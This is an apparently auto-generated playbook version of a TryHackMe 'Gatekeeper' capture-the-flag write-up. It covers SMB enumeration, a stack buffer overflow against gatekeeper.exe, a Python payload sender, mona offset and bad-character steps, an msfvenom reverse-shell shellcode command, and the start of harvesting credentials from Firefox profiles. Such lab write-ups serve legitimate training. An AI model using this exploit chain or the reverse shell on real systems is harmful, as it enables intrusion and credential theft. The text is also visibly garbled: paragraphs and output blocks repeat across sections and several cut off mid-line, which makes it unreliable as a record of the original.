# Gatekeeper

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F2B3347C702F50DB`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Gatekeeper/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Gatekeeper/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Gatekeeper room, you'll learn: Stack buffer overflow, FireFox profile credentials harvesting and more! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Gatekeeper room, you'll learn: Stack buffer overflow, FireFox profile credentials harvesting and more! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Gatekeeper and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- Service Enumeration
- SMB on Port 445
- SMB on Port 445 (command 2)

## Tools

nmap, netcat, python, strings, file, git, smbclient, impacket

## Phases

### analysis: Background

Can you get past the gate and through the fire? Difficulty: Medium Overall difficulty for me: Easy Initial foothold: Easy Privilege escalation: Easy

**Expected:** Defeat the Gatekeeper to break the chains. But beware, fire awaits on the other side.

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 11 ports are opened: Open Ports | Service 135,49152,49153,49154,49155,49163,49168 | Windows RPC 139,445 | SMB 3389 | RDP 31337 | Unknown

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# export RHOSTS={target_ip}
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# rustscan --ulimit 5000 -t 2000 --range=1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT      STATE SERVICE        REASON          VERSION
135/tcp   open  msrpc          syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn    syn-ack ttl 127 Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds   syn-ack ttl 127 Windows 7 Professional 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)
3389/tcp  open  ms-wbt-server? syn-ack ttl 127
|_ssl-date: 2022-10-16T10:43:53+00:00; -5s from scanner time.
| ssl-cert: Subject: commonName=gatekeeper
| Issuer: commonName=gatekeeper
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2022-10-15T09:22:50
| Not valid after:  2023-04

### analysis: SMB on Port 445

Listing all shares via smbclient: The Users share is not a default share. Users share: In the Share directory, we can see that there is a executable called gatekeeper.exe. Let's get that file! Let's take a look at that exe file! It's a 32-bit Windows executable. Looks like this executable is listening on port 31337, and we can send something to it!

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# smbclient -L \\\\$RHOSTS
Password for [WORKGROUP\nam]:

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	Users           Disk

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# file gatekeeper.exe  
gatekeeper.exe: PE32 executable (console) Intel 80386, for MS Windows
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# strings gatekeeper.exe 
!This program cannot be run in DOS mode.
[...]
\\VBOXSVR\dostackbufferoverflowgood\dostackbufferoverflowgood\Release\dostackbufferoverflowgood.pdb
[...]
WSAStartup failed: %d
31337
getaddrinfo failed: %d
socket() failed with error: %ld
bind() failed with error: %d
listen() failed with error: %ld
[+] Listening for connections.
accept failed: %d
Received connection from remote host.
Connection handed off to handler thread.
Please send shorter lines.
Bye!
[!] recvbuf exhausted. Giving up.
Client disconnected.
recv() failed: %d.
Bytes received: %d
exit
Client requested exit.
Hello %s!!!
send failed: %d
Bytes sent: %d

### analysis: SMB on Port 445 (command 2)

Listing all shares via smbclient: The Users share is not a default share. Users share: In the Share directory, we can see that there is a executable called gatekeeper.exe. Let's get that file! Let's take a look at that exe file! It's a 32-bit Windows executable. Looks like this executable is listening on port 31337, and we can send something to it!

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# smbclient \\\\$RHOSTS\\Users
Password for [WORKGROUP\nam]:
Try "help" to get a list of possible commands.
smb: \> dir
  .                                  DR        0  Thu May 14 21:57:08 2020
  ..                                 DR        0  Thu May 14 21:57:08 2020
  Default                           DHR        0  Tue Jul 14 03:07:31 2009
  desktop.ini                       AHS      174  Tue Jul 14 00:54:24 2009
  Share                               D        0  Thu May 14 21:58:07 2020
  
smb: \> cd Share
smb: \Share\> dir
  .                                   D        0  Thu May 14 21:58:07 2020
  ..                                  D        0  Thu May 14 21:58:07 2020
  gatekeeper.exe                      A    13312  Mon Apr 20 01:27:17 2020

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# file gatekeeper.exe  
gatekeeper.exe: PE32 executable (console) Intel 80386, for MS Windows
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# strings gatekeeper.exe 
!This program cannot be run in DOS mode.
[...]
\\VBOXSVR\dostackbufferoverflowgood\dostackbufferoverflowgood\Release\dostackbufferoverflowgood.pdb
[...]
WSAStartup failed: %d
31337
getaddrinfo failed: %d
socket() failed with error: %ld
bind() failed with error: %d
listen() failed with error: %ld
[+] Listening for connections.
accept failed: %d
Received connection from remote host.
Connection handed off to handler thread.
Please send shorter lines.
Bye!
[!] recvbuf exhausted. Giving up.
Client disconnected.
recv() failed: %d.
Bytes received: %d
exit
Client requested exit.
Hello %s!!!
send failed: %d
Bytes sent: %d

### analysis: SMB on Port 445 (command 3)

Listing all shares via smbclient: The Users share is not a default share. Users share: In the Share directory, we can see that there is a executable called gatekeeper.exe. Let's get that file! Let's take a look at that exe file! It's a 32-bit Windows executable. Looks like this executable is listening on port 31337, and we can send something to it!

Documented artifact:
smb: \Share\> get gatekeeper.exe

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# file gatekeeper.exe  
gatekeeper.exe: PE32 executable (console) Intel 80386, for MS Windows
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# strings gatekeeper.exe 
!This program cannot be run in DOS mode.
[...]
\\VBOXSVR\dostackbufferoverflowgood\dostackbufferoverflowgood\Release\dostackbufferoverflowgood.pdb
[...]
WSAStartup failed: %d
31337
getaddrinfo failed: %d
socket() failed with error: %ld
bind() failed with error: %d
listen() failed with error: %ld
[+] Listening for connections.
accept failed: %d
Received connection from remote host.
Connection handed off to handler thread.
Please send shorter lines.
Bye!
[!] recvbuf exhausted. Giving up.
Client disconnected.
recv() failed: %d.
Bytes received: %d
exit
Client requested exit.
Hello %s!!!
send failed: %d
Bytes sent: %d

### analysis: Gatekeeper.exe on Port 31337

Armed with the above information, let's nc into port 31337! In here, when I type something like test, it'll repeat: Hello . What if I type too many stuff that overflow the stack memory? It crashed! Now, let's transfer this execuable to our Windows virtual machine for exploiting buffer overflow locally.

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# nc -nv $RHOSTS 31337
(UNKNOWN) [{target_ip}] 31337 (?) open
test
Hello test!!!

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 -c "print('A'*100)"
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
...
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Hello AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA!!!
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

### analysis: Gatekeeper.exe on Port 31337 (command 2)

Armed with the above information, let's nc into port 31337! In here, when I type something like test, it'll repeat: Hello . What if I type too many stuff that overflow the stack memory? It crashed! Now, let's transfer this execuable to our Windows virtual machine for exploiting buffer overflow locally.

```bash
PS C:\Users\Student\Desktop> Invoke-WebRequest -Uri http://{target_ip}/gatekeeper.exe -Outfile gatekeeper.exe
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 -c "print('A'*100)"
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
...
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Hello AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA!!!
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

### exploitation: Initial Foothold

To exploit a buffer overflow vulnerability, we have to obtain the executable and finding various of stuff, like EIP offset, bad characters and more. To do so, I'll use a debugger called Immunity Debugger: First, run the gatekeeper.exe executable: Fire up Immunity Debugger with Administrator privilege: Attach the gatekeeper.exe process: Once attached, press F9 to Run the programme: Next, we need to connect to the debugging machine and send payload: To do this, I'll write a simple python script to

```py
#!/usr/bin/env python3

import socket

ip = '{target_ip}' # Your Windows VM IP
port = 31337 # The gatekeeper.exe listening port

payload = b'your_payload'

try:
	with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
		s.connect((ip, port))

		print('[+] Sending evil buffer...')
		s.send(payload + b'\r\n') # \r means the Enter key, \n means new line character
		print('[+] Done!')
except:
	print('[-] Unable to send/connect to the target.')
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona config -set workingfolder c:\mona%p
...
!mona pattern_create 1000
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona pattern_offset EIP_VALUE
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
# Generate array of all possible characters except the null byte(\x00):
!mona bytearray -cpb "\x00"
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona compare -f C:\monagatekeeper\bytearray.bin -a first_byte_of_the_badchars_array
...
!mona bytearray -cpb "\x00\x0a"
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona jmp -r esp
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# msfvenom -p windows/shell_reverse_tcp LHOST={target_ip} LPORT=443 EXITFUNC=thread -f python -v shellcode -b '\x00\x0a'
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86

### exploitation: Initial Foothold (command 2)

To exploit a buffer overflow vulnerability, we have to obtain the executable and finding various of stuff, like EIP offset, bad characters and more. To do so, I'll use a debugger called Immunity Debugger: First, run the gatekeeper.exe executable: Fire up Immunity Debugger with Administrator privilege: Attach the gatekeeper.exe process: Once attached, press F9 to Run the programme: Next, we need to connect to the debugging machine and send payload: To do this, I'll write a simple python script to

Documented artifact:
Received connection from remote host.
Connection handed off to handler thread.
Bytes received: 14
Bytes sent: 23
Client disconnected.

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona config -set workingfolder c:\mona%p
...
!mona pattern_create 1000
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona pattern_offset EIP_VALUE
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
# Generate array of all possible characters except the null byte(\x00):
!mona bytearray -cpb "\x00"
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona compare -f C:\monagatekeeper\bytearray.bin -a first_byte_of_the_badchars_array
...
!mona bytearray -cpb "\x00\x0a"
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona jmp -r esp
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# msfvenom -p windows/shell_reverse_tcp LHOST={target_ip} LPORT=443 EXITFUNC=thread -f python -v shellcode -b '\x00\x0a'
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86

### exploitation: Initial Foothold (command 3)

To exploit a buffer overflow vulnerability, we have to obtain the executable and finding various of stuff, like EIP offset, bad characters and more. To do so, I'll use a debugger called Immunity Debugger: First, run the gatekeeper.exe executable: Fire up Immunity Debugger with Administrator privilege: Attach the gatekeeper.exe process: Once attached, press F9 to Run the programme: Next, we need to connect to the debugging machine and send payload: To do this, I'll write a simple python script to

```py
payload = b'Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7[...]'
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona config -set workingfolder c:\mona%p
...
!mona pattern_create 1000
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona pattern_offset EIP_VALUE
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
# Generate array of all possible characters except the null byte(\x00):
!mona bytearray -cpb "\x00"
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona compare -f C:\monagatekeeper\bytearray.bin -a first_byte_of_the_badchars_array
...
!mona bytearray -cpb "\x00\x0a"
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# python3 exploit.py
[+] Sending evil buffer...
[+] Done!
...
!mona jmp -r esp
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Gatekeeper]
└─# msfvenom -p windows/shell_reverse_tcp LHOST={target_ip} LPORT=443 EXITFUNC=thread -f python -v shellcode -b '\x00\x0a'
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86

### analysis: natbat to mayor

Find the CPU architecture: It's 64-bit. Find local users: Found user: mayor and natbat He's inside the administrators group! In natbat Desktop directory, there is a Firefox.lnk shortcut file! Which means the target machine has FireFox installed! According to a FireFox official post, we can find all the profiles in %APPDATA%\Mozilla\Firefox\Profiles\! There are 2 profiles! Nothing weird in rajfzh3y.default profile. How about the ljfn812a.default-release profile? Also, according to their post, all

Documented artifact:
C:\Users\natbat\Desktop>net user

User accounts for \\GATEKEEPER

-------------------------------------------------------------------------------
Administrator            Guest                    mayor                    
natbat

**Expected:** C:\Users\natbat\Desktop>systeminfo 

Host Name:                 GATEKEEPER
OS Name:                   Microsoft Windows 7 Professional 
OS Version:                6.1.7601 Service Pack 1 Build 7601
[...]
System Type:               x64-based PC
...
C:\Users\natbat\Desktop>net user mayor
[...]
Local Group Memberships      *Administrators       *HomeUsers            
                             *Users                
[...]

C:\Users\natbat\Desktop>net user natbat
[...]
Local Group Memberships      *HomeUsers            *Users                
[...]
...
C:\Users\natbat\Desktop>dir
[...]
04/21/2020  05:00 PM             1,197 Firefox.lnk
[...]
...
C:\Users\natbat\Desktop>dir %APPDATA%\Mozilla\Firefox\Profiles\
[...]
05/14/2020  10:45 PM              ljfn812a.default-release
04/21/2020  05:00 PM              rajfzh3y.default
...
C:\Users\natbat\AppData\Roaming\Mozilla\Firefox\Profiles>dir rajfzh3y.default
[...]
04/21/2020  05:00 PM                47 times.json
...
C:\Users\natbat\AppData\Roaming\Mozilla\Firefox\Profiles>dir ljfn812a.default-release
[...]
05/14/2020  10:30 PM                24 addons.json
05/14/2020  10:23 PM             1,952 addonStartup.json.lz4
05/14/2020  1

### analysis: natbat to mayor (command 2)

Find the CPU architecture: It's 64-bit. Find local users: Found user: mayor and natbat He's inside the administrators group! In natbat Desktop directory, there is a Firefox.lnk shortcut file! Which means the target machine has FireFox installed! According to a FireFox official post, we can find all the profiles in %APPDATA%\Mozilla\Firefox\Profiles\! There are 2 profiles! Nothing weird in rajfzh3y.default profile. How about the ljfn812a.default-release profile? Also, according to their post, all

Documented artifact:
C:\Users\natbat\AppData\Roaming\Mozilla\Firefox\Profiles>net share

Share name   Resource                        Remark

-------------------------------------------------------------------------------
C$           C:\                             Default share                     
IPC$                                         Remote IPC                        
ADMIN$       C:\Windows                      Remote Admin                      
Users        C:\Users

**Expected:** C:\Users\natbat\Desktop>systeminfo 

Host Name:                 GATEKEEPER
OS Name:                   Microsoft Windows 7 Professional 
OS Version:                6.1.7601 Service Pack 1 Build 7601
[...]
System Type:               x64-based PC
...
C:\Users\natbat\Desktop>net user mayor
[...]
Local Group Memberships      *Administrators       *HomeUsers            
                             *Users                
[...]

C:\Users\natbat\Desktop>net user natbat
[...]
Local Group Memberships      *HomeUsers            *Users                
[...]
...
C:\Users\natbat\Desktop>dir
[...]
04/21/2020  05:00 PM             1,197 Firefox.lnk
[...]
...
C:\Users\natbat\Desktop>dir %APPDATA%\Mozilla\Firefox\Profiles\
[...]
05/14/2020  10:45 PM              ljfn812a.default-release
04/21/2020  05:00 PM              rajfzh3y.default
...
C:\Users\natbat\AppData\Roaming\Mozilla\Firefox\Profiles>dir rajfzh3y.default
[...]
04/21/2020  05:00 PM                47 times.json
...
C:\Users\natbat\AppData\Roaming\Mozilla\Firefox\Profiles>dir ljfn812a.default-release
[...]
05/14/2020  10:30 PM                24 addons.json
05/14/2020  10:23 PM             1,952 addonStartup.json.lz4
05/14/2020  1

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Gatekeeper/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Gatekeeper/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
